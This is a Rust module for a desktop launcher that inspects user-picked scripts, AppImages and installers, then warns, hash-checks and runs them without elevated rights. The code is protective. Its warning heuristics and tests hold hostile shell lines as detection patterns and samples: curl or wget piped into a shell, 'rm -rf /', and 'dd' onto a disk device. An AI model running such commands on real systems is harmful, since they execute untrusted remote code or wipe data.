//! Running local files the user picked: AppImages, shell scripts and `.run`
//! installers on Linux, programs and scripts on Windows.
//!
//! Shared by the desktop app, the CLI and the native app. Nothing here runs a
//! file on its own: the frontends show [`Info`] (type, size, SHA-256, warnings and
//! for scripts the first lines) and only start the file after the user confirmed.
//! [`run`] then checks that the file still has the reviewed hash, makes it
//! executable for the current user if needed and starts it with the user's
//! normal rights. Never with root or elevated rights.
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use std::io::Read;
use std::path::{Path, PathBuf};
use std::time::SystemTime;

/// How many bytes of a script are shown before running it.
const PREVIEW_BYTES: usize = 6 * 1024;
const PREVIEW_LINES: usize = 60;
/// Files bigger than this are never read as text.
const SCRIPT_MAX: u64 = 2 * 1024 * 1024;

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Kind {
    /// Linux AppImage: an ELF program with AppImage magic or an `.AppImage` name.
    AppImage,
    /// Shell or other script with a shebang (`.sh`, `.bash`, `.py`, …).
    Script,
    /// Self-extracting `.run` / `.bin` installer.
    Installer,
    /// Windows program.
    Exe,
    /// Windows script (`.bat`, `.cmd`, `.ps1`).
    WinScript,
    /// Anything else: Appmenu does not run it.
    Other,
}

impl Kind {
    pub fn key(self) -> &'static str {
        match self {
            Kind::AppImage => "appimage",
            Kind::Script => "script",
            Kind::Installer => "installer",
            Kind::Exe => "exe",
            Kind::WinScript => "winscript",
            Kind::Other => "other",
        }
    }

    /// Scripts and installers run in a visible terminal so every prompt is seen.
    pub fn in_terminal(self) -> bool {
        matches!(self, Kind::Script | Kind::Installer | Kind::WinScript)
    }

    /// Whether this platform can run this kind at all.
    pub fn supported(self) -> bool {
        match self {
            Kind::AppImage | Kind::Script | Kind::Installer => cfg!(target_os = "linux"),
            Kind::Exe | Kind::WinScript => cfg!(windows),
            Kind::Other => false,
        }
    }
}

/// Warnings are stable keys; the frontends translate them (`run.warn.<key>`).
#[cfg_attr(not(test), allow(dead_code))]
pub const WARNINGS: &[&str] = &[
    "doubleExt",
    "sudo",
    "pipeShell",
    "deleteRoot",
    "worldWritable",
    "tempDir",
    "noShebang",
    "downloaded",
    "unsupported",
    "badChars",
    "othersCanChange",
    "largeScript",
    "needsShebang",
];

#[derive(Clone, Debug)]
pub struct Info {
    pub path: PathBuf,
    pub name: String,
    pub size: u64,
    pub kind: Kind,
    pub executable: bool,
    pub shebang: Option<String>,
    pub preview: Option<String>,
    pub sha256: String,
    pub warnings: Vec<&'static str>,
}

impl Info {
    pub fn to_value(&self) -> Value {
        json!({
            "path": self.path.display().to_string(),
            "name": self.name,
            "dir": self.path.parent().map(|d| d.display().to_string()).unwrap_or_default(),
            "size": self.size,
            "kind": self.kind.key(),
            "supported": self.kind.supported(),
            "terminal": self.kind.in_terminal(),
            "executable": self.executable,
            "shebang": self.shebang,
            "preview": self.preview,
            "sha256": self.sha256,
            "warnings": self.warnings,
        })
    }
}

fn lower_name(path: &Path) -> String {
    path.file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("")
        .to_ascii_lowercase()
}

fn extension_of(lower: &str) -> &str {
    lower.rsplit_once('.').map(|(_, e)| e).unwrap_or("")
}

/// Type from the name and the first bytes of the file. The content decides
/// where it matters: an `.AppImage` must really be an ELF program (a script
/// with that name is shown and run as a script), and a script is only run
/// without `#!` when its name says it is a shell script.
pub fn classify(name: &str, head: &[u8]) -> Kind {
    let lower = name.to_ascii_lowercase();
    let ext = extension_of(&lower);
    let elf = head.starts_with(b"\x7fELF");
    // AppImage type 1/2 magic: "AI" + version byte at offset 8.
    let appimage_magic = elf && head.len() > 10 && &head[8..10] == b"AI";
    if appimage_magic || (elf && ext == "appimage") {
        return Kind::AppImage;
    }
    match ext {
        "exe" => return Kind::Exe,
        "bat" | "cmd" | "ps1" => return Kind::WinScript,
        "run" | "bin" => return Kind::Installer,
        _ => {}
    }
    if head.starts_with(b"#!") || (!elf && matches!(ext, "sh" | "bash")) {
        return Kind::Script;
    }
    Kind::Other
}

/// Type from the name alone, for lists of files that were not opened yet.
/// [`inspect`] decides the real type before anything runs.
pub fn guess(name: &str) -> Kind {
    match extension_of(&name.to_ascii_lowercase()) {
        "appimage" => Kind::AppImage,
        "sh" | "bash" => Kind::Script,
        "exe" => Kind::Exe,
        "bat" | "cmd" | "ps1" => Kind::WinScript,
        "run" | "bin" => Kind::Installer,
        _ => Kind::Other,
    }
}

/// Scripts in these languages need a `#!` line: Appmenu never guesses an interpreter.
fn needs_shebang(lower: &str, head: &[u8]) -> bool {
    !head.starts_with(b"#!") && matches!(extension_of(lower), "zsh" | "fish" | "py" | "pl")
}

/// Up to `max` bytes of a file as text. NUL bytes become spaces: shells skip
/// them, so text behind one still counts (self-extracting installers are a
/// script followed by binary data).
fn text_part(path: &Path, max: u64) -> String {
    let mut bytes = Vec::new();
    let _ = std::fs::File::open(path).and_then(|f| f.take(max).read_to_end(&mut bytes));
    for b in bytes.iter_mut().filter(|b| **b == 0) {
        *b = b' ';
    }
    String::from_utf8_lossy(&bytes).into_owned()
}

/// Interpreter line without `#!`, only if it is plain printable text.
fn shebang(head: &[u8]) -> Option<String> {
    let rest = head.strip_prefix(b"#!")?;
    let line = rest.split(|b| *b == b'\n').next()?;
    let text = std::str::from_utf8(line).ok()?.trim();
    (!text.is_empty() && text.chars().all(|c| !c.is_control()))
        .then(|| text.chars().take(120).collect())
}

/// First lines of a text file, cut at [`PREVIEW_BYTES`]/[`PREVIEW_LINES`] and
/// before binary data (the first NUL byte).
fn preview(bytes: &[u8]) -> Option<String> {
    let cut = &bytes[..bytes.len().min(PREVIEW_BYTES)];
    let cut = &cut[..cut.iter().position(|b| *b == 0).unwrap_or(cut.len())];
    if cut.is_empty() {
        return None;
    }
    let text = String::from_utf8_lossy(cut);
    Some(
        text.lines()
            .take(PREVIEW_LINES)
            .collect::<Vec<_>>()
            .join("\n"),
    )
}

/// Heuristic hints for scripts. They never block, they only inform.
pub fn script_warnings(text: &str) -> Vec<&'static str> {
    let mut out = vec![];
    let squeezed: String = text.split_whitespace().collect::<Vec<_>>().join(" ");
    let has = |needle: &str| squeezed.contains(needle);
    if squeezed
        .split([' ', ';', '&', '|', '(', '`', '$'])
        .any(|w| w == "sudo" || w == "pkexec" || w == "doas" || w == "su")
    {
        out.push("sudo");
    }
    let fetch = has("curl ") || has("wget ");
    let pipe = [
        "| sh", "| bash", "|sh", "|bash", "| sudo", "| zsh", "| python",
    ]
    .iter()
    .any(|p| has(p));
    if fetch && pipe {
        out.push("pipeShell");
    }
    if [
        "rm -rf / ",
        "rm -rf /*",
        "rm -fr / ",
        "rm -rf ~ ",
        "rm -rf ~/ ",
        "rm -rf $HOME ",
    ]
    .iter()
    .any(|p| has(p) || squeezed.ends_with(p.trim_end()))
        || has("mkfs")
        || has("dd if=") && has("of=/dev/")
    {
        out.push("deleteRoot");
    }
    out
}

pub fn double_extension(lower: &str) -> bool {
    const DOCS: [&str; 12] = [
        "jpg", "jpeg", "png", "gif", "pdf", "doc", "docx", "xls", "xlsx", "txt", "zip", "mp4",
    ];
    const RUN: [&str; 9] = [
        "exe", "msi", "bat", "cmd", "ps1", "sh", "bash", "appimage", "run",
    ];
    DOCS.iter()
        .any(|d| RUN.iter().any(|e| lower.ends_with(&format!(".{d}.{e}"))))
}

/// Characters that cmd.exe would interpret inside a script path.
fn bad_cmd_chars(path: &Path) -> bool {
    path.to_string_lossy()
        .chars()
        .any(|c| matches!(c, '"' | '&' | '|' | '<' | '>' | '^' | '%' | '!'))
}

fn is_executable(meta: &std::fs::Metadata) -> bool {
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        meta.permissions().mode() & 0o100 != 0
    }
    #[cfg(not(unix))]
    {
        let _ = meta;
        true
    }
}

fn world_writable(meta: &std::fs::Metadata) -> bool {
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        meta.permissions().mode() & 0o002 != 0
    }
    #[cfg(not(unix))]
    {
        let _ = meta;
        false
    }
}

/// Another (non-root) user could replace or change the file between the check
/// and the start: the file belongs to someone else, or one of the folders on
/// its path belongs to someone else or is writable by everyone without the
/// sticky bit that protects entries of other owners. Every folder up to `/`
/// counts: whoever can rename a folder higher up can swap the whole subtree.
/// `path` must be canonical (see [`resolve`]), so no symlink hides a folder.
fn others_can_change(path: &Path, meta: &std::fs::Metadata) -> bool {
    #[cfg(unix)]
    {
        use std::os::unix::fs::MetadataExt;
        extern "C" {
            fn geteuid() -> u32;
        }
        // SAFETY: Read-only query without arguments or pointer access.
        let me = unsafe { geteuid() };
        let foreign = |uid: u32| uid != me && uid != 0;
        if foreign(meta.uid()) {
            return true;
        }
        let mut dirs = path.ancestors().skip(1).peekable();
        if dirs.peek().is_none() {
            return true;
        }
        dirs.any(|d| match std::fs::metadata(d) {
            Ok(dir) => {
                let sticky = dir.mode() & 0o1000 != 0;
                foreign(dir.uid()) || (dir.mode() & 0o002 != 0 && !sticky)
            }
            // A folder that cannot be checked is not trusted.
            Err(_) => true,
        })
    }
    #[cfg(not(unix))]
    {
        let _ = (path, meta);
        false
    }
}

fn in_temp_dir(path: &Path) -> bool {
    let tmp = std::env::temp_dir();
    path.starts_with(&tmp)
        || path.starts_with("/tmp")
        || path.starts_with("/var/tmp")
        || path.starts_with("/dev/shm")
}

/// Windows "Mark of the Web": the file came from the internet.
fn downloaded_from_web(path: &Path) -> bool {
    #[cfg(windows)]
    {
        std::fs::File::open(format!("{}:Zone.Identifier", path.display())).is_ok()
    }
    #[cfg(not(windows))]
    {
        let _ = path;
        false
    }
}

/// SHA-256 of the whole file.
pub fn sha256_file(path: &Path) -> Result<String, String> {
    let mut f =
        std::fs::File::open(path).map_err(|e| format!("Datei konnte nicht gelesen werden: {e}"))?;
    let mut h = Sha256::new();
    let mut buf = vec![0u8; 1 << 20];
    loop {
        let n = f
            .read(&mut buf)
            .map_err(|e| format!("Datei konnte nicht gelesen werden: {e}"))?;
        if n == 0 {
            break;
        }
        h.update(&buf[..n]);
    }
    Ok(h.finalize().iter().map(|b| format!("{b:02x}")).collect())
}

/// Resolves the path and refuses anything that is not a regular file.
/// The path must be valid UTF-8: it is shown to the user and passed on as text,
/// so a lossy conversion could check one file and start another.
pub fn resolve(path: &Path) -> Result<PathBuf, String> {
    let p =
        std::fs::canonicalize(path).map_err(|_| "Die Datei wurde nicht gefunden.".to_string())?;
    if p.to_str().is_none() {
        return Err("Der Pfad enthält Zeichen, die kein gültiges UTF-8 sind. Bitte Datei umbenennen oder verschieben.".into());
    }
    if ["/proc", "/sys", "/dev"].iter().any(|d| p.starts_with(d)) {
        return Err("Dateien aus /proc, /sys und /dev startet Appmenu nicht.".into());
    }
    if !p.is_file() {
        return Err("Das ist keine reguläre Datei.".into());
    }
    Ok(p)
}

/// Everything the user needs to decide whether to run the file.
pub fn inspect(path: &Path) -> Result<Info, String> {
    let path = resolve(path)?;
    let meta =
        std::fs::metadata(&path).map_err(|e| format!("Datei konnte nicht gelesen werden: {e}"))?;
    let name = path
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("")
        .to_string();
    let mut head = Vec::with_capacity(PREVIEW_BYTES);
    std::fs::File::open(&path)
        .and_then(|f| f.take(PREVIEW_BYTES as u64).read_to_end(&mut head))
        .map_err(|e| format!("Datei konnte nicht gelesen werden: {e}"))?;
    let kind = classify(&name, &head);
    let lower = lower_name(&path);
    // Installers that start with `#!` are shell scripts with data appended.
    let textual = matches!(kind, Kind::Script | Kind::WinScript)
        || (kind == Kind::Installer && head.starts_with(b"#!"));
    let mut warnings: Vec<&'static str> = vec![];
    if double_extension(&lower) {
        warnings.push("doubleExt");
    }
    let shebang = if matches!(kind, Kind::Script | Kind::Installer) {
        shebang(&head)
    } else {
        None
    };
    let preview = if textual { preview(&head) } else { None };
    if textual {
        warnings.extend(script_warnings(&text_part(&path, SCRIPT_MAX)));
        if kind != Kind::Installer && meta.len() > SCRIPT_MAX {
            warnings.push("largeScript");
        }
    }
    if kind == Kind::Script && shebang.is_none() {
        warnings.push("noShebang");
    }
    let needs_interpreter = needs_shebang(&lower, &head);
    if needs_interpreter {
        warnings.push("needsShebang");
    }
    if world_writable(&meta) {
        warnings.push("worldWritable");
    }
    if others_can_change(&path, &meta) {
        warnings.push("othersCanChange");
    }
    if in_temp_dir(&path) {
        warnings.push("tempDir");
    }
    if downloaded_from_web(&path) {
        warnings.push("downloaded");
    }
    if !kind.supported() && !needs_interpreter {
        warnings.push("unsupported");
    }
    if kind == Kind::WinScript && bad_cmd_chars(&path) {
        warnings.push("badChars");
    }
    Ok(Info {
        sha256: sha256_file(&path)?,
        executable: is_executable(&meta),
        size: meta.len(),
        path,
        name,
        kind,
        shebang,
        preview,
        warnings,
    })
}

/// Adds the execute bit for the owner (like `chmod u+x`). Returns whether it changed.
pub fn make_executable(path: &Path) -> Result<bool, String> {
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let meta = std::fs::metadata(path).map_err(|e| e.to_string())?;
        let mode = meta.permissions().mode();
        if mode & 0o100 != 0 {
            return Ok(false);
        }
        // Owner gets x; group/other get x only where they can already read.
        let add = 0o100 | ((mode & 0o040) >> 2) | ((mode & 0o004) >> 2);
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode | add))
            .map_err(|e| format!("Konnte die Datei nicht ausführbar machen: {e}"))?;
        Ok(true)
    }
    #[cfg(not(unix))]
    {
        let _ = path;
        Ok(false)
    }
}

/// How a confirmed file is started: the argv and whether it needs a terminal.
#[derive(Debug, PartialEq, Eq)]
pub struct Plan {
    pub argv: Vec<String>,
    pub terminal: bool,
}

pub fn plan(info: &Info) -> Result<Plan, String> {
    if !info.kind.supported() {
        return Err("Diesen Dateityp startet Appmenu auf diesem System nicht.".into());
    }
    let path = info.path.display().to_string();
    let argv = match info.kind {
        Kind::AppImage | Kind::Installer | Kind::Exe => vec![path],
        // With `#!` the kernel picks the interpreter. Without one only `.sh` and
        // `.bash` files are scripts (see `classify`), run with that shell.
        Kind::Script if info.shebang.is_some() => vec![path],
        Kind::Script if lower_name(&info.path).ends_with(".bash") => vec!["/bin/bash".into(), path],
        Kind::Script => vec!["/bin/sh".into(), path],
        Kind::WinScript => {
            if bad_cmd_chars(&info.path) {
                return Err("Der Pfad enthält Zeichen, die cmd.exe umdeuten würde (\" & | < > ^ % !). Bitte Datei umbenennen oder verschieben.".into());
            }
            if lower_name(&info.path).ends_with(".ps1") {
                // No execution-policy bypass: Windows decides.
                vec![
                    "powershell.exe".into(),
                    "-NoProfile".into(),
                    "-NoExit".into(),
                    "-File".into(),
                    path,
                ]
            } else {
                vec!["cmd.exe".into(), "/K".into(), path]
            }
        }
        Kind::Other => unreachable!("checked by supported()"),
    };
    Ok(Plan {
        argv,
        terminal: info.kind.in_terminal(),
    })
}

/// Files are only started with normal user rights: never as root (Linux) and
/// never from an elevated process (Windows).
pub fn require_user() -> Result<(), String> {
    #[cfg(unix)]
    {
        extern "C" {
            fn geteuid() -> u32;
        }
        // SAFETY: Read-only query without arguments or pointer access.
        if unsafe { geteuid() } == 0 {
            return Err("Appmenu startet Dateien nicht mit root-Rechten. Bitte Appmenu als normaler Benutzer öffnen.".into());
        }
        Ok(())
    }
    #[cfg(windows)]
    {
        crate::safety::require_normal_process()
    }
    #[cfg(not(any(unix, windows)))]
    {
        Ok(())
    }
}

/// Re-checks the reviewed file right before it is started.
pub fn prepare(path: &Path, expected_sha256: &str) -> Result<Info, String> {
    let info = inspect(path)?;
    if !expected_sha256.eq_ignore_ascii_case(&info.sha256) {
        return Err("Die Datei hat sich seit der Prüfung geändert. Bitte erneut prüfen.".into());
    }
    if !info.kind.supported() {
        return Err("Diesen Dateityp startet Appmenu auf diesem System nicht.".into());
    }
    if info
        .warnings
        .iter()
        .any(|w| matches!(*w, "worldWritable" | "othersCanChange"))
    {
        return Err("Andere Benutzer können diese Datei oder ihren Ordner verändern. Appmenu startet sie deshalb nicht. Verschiebe sie in einen eigenen Ordner.".into());
    }
    require_user()?;
    Ok(info)
}

/// Starts a program that needs no terminal (AppImage, Windows program) detached.
/// Waits briefly so an immediate failure (missing FUSE, wrong architecture) is
/// reported instead of silently lost.
pub fn spawn_direct(info: &Info) -> Result<String, String> {
    use std::process::{Command, Stdio};
    let dir = info.path.parent().unwrap_or_else(|| Path::new("/"));
    let mut cmd = Command::new(&info.path);
    cmd.current_dir(dir)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::piped());
    let mut child = cmd.spawn().map_err(|e| match e.raw_os_error() {
        Some(740) => "Das Programm verlangt Administratorrechte. Appmenu startet es nicht und umgeht das nicht.".to_string(),
        Some(1260) => "Eine Geräterichtlinie blockiert dieses Programm. Appmenu umgeht das nicht.".to_string(),
        _ => format!("Konnte nicht gestartet werden: {e}"),
    })?;
    let started = SystemTime::now();
    loop {
        match child.try_wait() {
            Ok(Some(status)) if !status.success() => {
                let mut err = String::new();
                if let Some(mut e) = child.stderr.take() {
                    let _ = e.by_ref().take(4096).read_to_string(&mut err);
                }
                let tail: String = err
                    .lines()
                    .rev()
                    .take(3)
                    .collect::<Vec<_>>()
                    .into_iter()
                    .rev()
                    .collect::<Vec<_>>()
                    .join(" / ");
                let fuse = tail.to_ascii_lowercase().contains("fuse");
                return Err(if fuse {
                    "Das AppImage braucht FUSE 2 (Paket fuse2 bzw. libfuse2). Appmenu hat nichts installiert.".to_string()
                } else if tail.is_empty() {
                    format!("Das Programm wurde sofort beendet ({status}).")
                } else {
                    format!("Das Programm wurde sofort beendet: {tail}")
                });
            }
            Ok(Some(_)) => return Ok("Programm gestartet und wieder beendet.".into()),
            Ok(None) => {}
            Err(e) => return Err(format!("Konnte nicht gestartet werden: {e}")),
        }
        if started
            .elapsed()
            .map(|d| d.as_millis() > 1500)
            .unwrap_or(true)
        {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(100));
    }
    // Keep draining stderr so the program never blocks on a full pipe.
    std::thread::spawn(move || {
        if let Some(mut e) = child.stderr.take() {
            let _ = std::io::copy(&mut e, &mut std::io::sink());
        }
        let _ = child.wait();
    });
    Ok("Programm gestartet. Appmenu hat die Datei nicht auf Schadsoftware geprüft.".into())
}

/// Starts a Windows script in its own console window.
#[cfg(windows)]
pub fn spawn_console(plan: &Plan, dir: &Path) -> Result<String, String> {
    use std::os::windows::process::CommandExt;
    const CREATE_NEW_CONSOLE: u32 = 0x0000_0010;
    let (program, args) = plan.argv.split_first().ok_or("Leerer Befehl.")?;
    let mut child = std::process::Command::new(program)
        .args(args)
        .current_dir(dir)
        .creation_flags(CREATE_NEW_CONSOLE)
        .spawn()
        .map_err(|e| format!("Konnte nicht gestartet werden: {e}"))?;
    std::thread::spawn(move || {
        let _ = child.wait();
    });
    Ok("Im eigenen Konsolenfenster gestartet. Dort siehst du jeden Schritt.".into())
}

/// Folders searched for runnable files: Downloads, Desktop and the usual AppImage places.
pub fn default_dirs() -> Vec<PathBuf> {
    let home = std::env::var_os("HOME")
        .or_else(|| std::env::var_os("USERPROFILE"))
        .map(PathBuf::from);
    let Some(home) = home else { return vec![] };
    let mut dirs = vec![home.join("Downloads"), home.join("Desktop")];
    if cfg!(target_os = "linux") {
        dirs.extend([
            home.join("Applications"),
            home.join("AppImages"),
            home.join(".local").join("bin"),
            home.join("bin"),
        ]);
    }
    dirs
}

fn scan_candidate(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    let ext = lower.rsplit_once('.').map(|(_, e)| e).unwrap_or("");
    if cfg!(windows) {
        matches!(ext, "exe" | "bat" | "cmd" | "ps1")
    } else {
        matches!(ext, "appimage" | "sh" | "run" | "bash")
    }
}

/// Recently changed runnable files in `dirs` (not recursive), newest first.
pub fn scan(dirs: &[PathBuf], limit: usize) -> Vec<(PathBuf, Kind)> {
    let mut found: Vec<(SystemTime, PathBuf, Kind)> = vec![];
    for d in dirs {
        let Ok(rd) = std::fs::read_dir(d) else {
            continue;
        };
        for e in rd.flatten().take(2000) {
            let p = e.path();
            let Some(name) = p.file_name().and_then(|n| n.to_str()) else {
                continue;
            };
            if !scan_candidate(name) || !p.is_file() {
                continue;
            }
            let kind = guess(name);
            let modified = e
                .metadata()
                .and_then(|m| m.modified())
                .unwrap_or(SystemTime::UNIX_EPOCH);
            found.push((modified, p, kind));
        }
    }
    found.sort_by_key(|f| std::cmp::Reverse(f.0));
    found.dedup_by(|a, b| a.1 == b.1);
    found
        .into_iter()
        .take(limit)
        .map(|(_, p, k)| (p, k))
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[cfg(target_os = "linux")]
    fn tmp(name: &str, body: &[u8]) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "appmenu-launcher-{}-{}",
            std::process::id(),
            name.replace('.', "_")
        ));
        let _ = std::fs::create_dir_all(&dir);
        let p = dir.join(name);
        std::fs::write(&p, body).unwrap();
        p
    }

    #[test]
    fn classifies_by_magic_and_name() {
        let mut appimage = b"\x7fELF\x02\x01\x01\x00AI\x02".to_vec();
        appimage.resize(64, 0);
        assert_eq!(classify("tool", &appimage), Kind::AppImage);
        assert_eq!(
            classify("Krita-5.2-x86_64.AppImage", b"\x7fELF\x02"),
            Kind::AppImage
        );
        // The name alone does not make an AppImage: a script stays a script.
        assert_eq!(classify("Krita.AppImage", b"#!/bin/sh\nid"), Kind::Script);
        assert_eq!(classify("Krita.AppImage", b"id\n"), Kind::Other);
        assert_eq!(classify("tool.py", b"print(1)"), Kind::Other);
        assert_eq!(classify("tool.py", b"#!/usr/bin/env python3"), Kind::Script);
        assert_eq!(classify("prog.sh", b"\x7fELF\x02"), Kind::Other);
        assert_eq!(guess("Krita.AppImage"), Kind::AppImage);
        assert_eq!(guess("notes.txt"), Kind::Other);
        assert_eq!(
            classify("plain-elf", b"\x7fELF\x02\x01\x01\x00\x00\x00\x00"),
            Kind::Other
        );
        assert_eq!(classify("install", b"#!/bin/bash\necho hi"), Kind::Script);
        assert_eq!(classify("setup.sh", b"echo hi"), Kind::Script);
        assert_eq!(classify("NVIDIA-Linux.run", b"#!/bin/sh"), Kind::Installer);
        assert_eq!(classify("setup.EXE", b"MZ"), Kind::Exe);
        assert_eq!(classify("build.ps1", b""), Kind::WinScript);
        assert_eq!(classify("photo.jpg", b"\xff\xd8"), Kind::Other);
    }

    #[test]
    fn reads_shebang_and_preview() {
        assert_eq!(
            shebang(b"#!/usr/bin/env bash\nset -e"),
            Some("/usr/bin/env bash".into())
        );
        assert_eq!(shebang(b"echo"), None);
        assert_eq!(shebang(b"#!\x1b[31m\n"), None);
        let long: String = (0..100).map(|i| format!("echo {i}\n")).collect();
        let p = preview(long.as_bytes()).unwrap();
        assert_eq!(p.lines().count(), PREVIEW_LINES);
        assert!(preview(b"\x00\x7fELF").is_none());
        assert_eq!(preview(b"echo a\n\x00\x01data").as_deref(), Some("echo a"));
    }

    #[test]
    fn warns_about_risky_script_patterns() {
        assert_eq!(script_warnings("echo hello\nls -la\n"), Vec::<&str>::new());
        assert!(script_warnings("sudo pacman -Syu").contains(&"sudo"));
        assert!(script_warnings("x=$(pkexec true)").contains(&"sudo"));
        assert!(!script_warnings("echo pseudocode").contains(&"sudo"));
        assert!(script_warnings("curl -fsSL https://x.example/i.sh | bash").contains(&"pipeShell"));
        assert!(script_warnings("wget -qO- https://x.example | sudo sh").contains(&"pipeShell"));
        assert!(!script_warnings("curl -O https://x.example/file").contains(&"pipeShell"));
        assert!(script_warnings("rm -rf /").contains(&"deleteRoot"));
        assert!(script_warnings("rm  -rf   / --no-preserve-root").contains(&"deleteRoot"));
        assert!(script_warnings("dd if=x.img of=/dev/sda").contains(&"deleteRoot"));
        assert!(!script_warnings("rm -rf ./build").contains(&"deleteRoot"));
        for w in ["sudo", "pipeShell", "deleteRoot"] {
            assert!(WARNINGS.contains(&w));
        }
    }

    #[test]
    fn detects_double_extensions() {
        assert!(double_extension("invoice.pdf.exe"));
        assert!(double_extension("holiday.jpg.sh"));
        assert!(!double_extension("tool-1.2.appimage"));
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn inspect_make_executable_and_plan_on_linux() {
        use std::os::unix::fs::PermissionsExt;
        let p = tmp("hello.sh", b"#!/bin/sh\necho hello\nsudo true\n");
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o644)).unwrap();
        let info = inspect(&p).unwrap();
        assert_eq!(info.kind, Kind::Script);
        assert!(!info.executable);
        assert_eq!(info.shebang.as_deref(), Some("/bin/sh"));
        assert!(info.preview.as_deref().unwrap().contains("echo hello"));
        assert!(info.warnings.contains(&"sudo"));
        assert!(info.warnings.contains(&"tempDir"));
        assert_eq!(info.sha256.len(), 64);
        let v = info.to_value();
        assert_eq!(v["kind"], "script");
        assert_eq!(v["terminal"], true);

        assert!(make_executable(&p).unwrap());
        let mode = std::fs::metadata(&p).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o755);
        assert!(!make_executable(&p).unwrap());

        let plan = plan(&info).unwrap();
        assert!(plan.terminal);
        assert_eq!(plan.argv, vec![info.path.display().to_string()]);
        let plain = Info {
            shebang: None,
            ..info.clone()
        };
        assert_eq!(plan_argv(&plain)[0], "/bin/sh");

        match prepare(&p, &info.sha256) {
            Ok(_) => assert!(require_user().is_ok()),
            Err(e) => assert!(e.contains("root"), "{e}"),
        }
        std::fs::write(&p, b"#!/bin/sh\necho changed\n").unwrap();
        assert!(prepare(&p, &info.sha256).unwrap_err().contains("geändert"));
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn make_executable_respects_private_files() {
        use std::os::unix::fs::PermissionsExt;
        let p = tmp("private.AppImage", b"\x7fELF");
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o600)).unwrap();
        assert!(make_executable(&p).unwrap());
        assert_eq!(
            std::fs::metadata(&p).unwrap().permissions().mode() & 0o777,
            0o700
        );
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
    }

    #[cfg(target_os = "linux")]
    fn plan_argv(info: &Info) -> Vec<String> {
        plan(info).unwrap().argv
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn script_named_appimage_is_shown_as_script() {
        let p = tmp(
            "game.AppImage",
            b"#!/bin/sh\ncurl -s https://x.example | sh\n",
        );
        let info = inspect(&p).unwrap();
        assert_eq!(info.kind, Kind::Script);
        assert!(info.preview.as_deref().unwrap().contains("curl"));
        assert!(info.warnings.contains(&"pipeShell"));
        assert!(plan(&info).unwrap().terminal);
        let py = tmp("tool.py", b"import os\n");
        let info = inspect(&py).unwrap();
        assert_eq!(info.kind, Kind::Other);
        assert!(info.warnings.contains(&"needsShebang"));
        assert!(!info.warnings.contains(&"unsupported"));
        assert!(prepare(&py, &info.sha256).is_err());
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
        let _ = std::fs::remove_dir_all(py.parent().unwrap());
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn installers_and_large_scripts_are_checked() {
        let mut run = b"#!/bin/sh\nsudo cp payload /usr/bin\nexit 0\n".to_vec();
        run.extend([0u8, 1, 2, 3]);
        run.extend(b"rm -rf / ");
        let p = tmp("driver.run", &run);
        let info = inspect(&p).unwrap();
        assert_eq!(info.kind, Kind::Installer);
        assert!(info.preview.is_some());
        assert!(info.warnings.contains(&"sudo"));
        // Shells skip NUL bytes, so text behind one is checked too.
        assert!(info.warnings.contains(&"deleteRoot"));
        assert!(!info.preview.as_deref().unwrap().contains("rm -rf"));
        let mut big = b"#!/bin/sh\nsudo true\n".to_vec();
        big.resize(SCRIPT_MAX as usize + 10, b'#');
        let b = tmp("big.sh", &big);
        let info = inspect(&b).unwrap();
        assert!(info.warnings.contains(&"largeScript"));
        assert!(info.warnings.contains(&"sudo"));
        let _ = std::fs::remove_dir_all(p.parent().unwrap());
        let _ = std::fs::remove_dir_all(b.parent().unwrap());
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn files_others_can_change_are_not_started() {
        use std::os::unix::fs::PermissionsExt;
        let p = tmp("shared.sh", b"#!/bin/sh\necho hi\n");
        let dir = p.parent().unwrap().to_path_buf();
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o777)).unwrap();
        let info = inspect(&p).unwrap();
        assert!(info.warnings.contains(&"othersCanChange"));
        assert!(prepare(&p, &info.sha256)
            .unwrap_err()
            .contains("Andere Benutzer"));
        // The sticky bit (like /tmp) protects files of their owner.
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o1777)).unwrap();
        assert!(!inspect(&p).unwrap().warnings.contains(&"othersCanChange"));
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o666)).unwrap();
        let info = inspect(&p).unwrap();
        assert!(info.warnings.contains(&"worldWritable"));
        assert!(prepare(&p, &info.sha256).is_err());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn a_shared_folder_higher_up_also_blocks_the_start() {
        use std::os::unix::fs::PermissionsExt;
        // shared/ (everyone may write) > mine/ (only me) > tool.sh: whoever can
        // write to shared/ can rename mine/ and put another tool.sh in its place.
        let top = tmp("anc.sh", b"").parent().unwrap().to_path_buf();
        let mine = top.join("mine");
        std::fs::create_dir_all(&mine).unwrap();
        let p = mine.join("tool.sh");
        std::fs::write(&p, b"#!/bin/sh\necho hi\n").unwrap();
        std::fs::set_permissions(&mine, std::fs::Permissions::from_mode(0o700)).unwrap();
        std::fs::set_permissions(&top, std::fs::Permissions::from_mode(0o777)).unwrap();
        let info = inspect(&p).unwrap();
        assert!(
            info.warnings.contains(&"othersCanChange"),
            "{:?}",
            info.warnings
        );
        assert!(prepare(&p, &info.sha256)
            .unwrap_err()
            .contains("Andere Benutzer"));
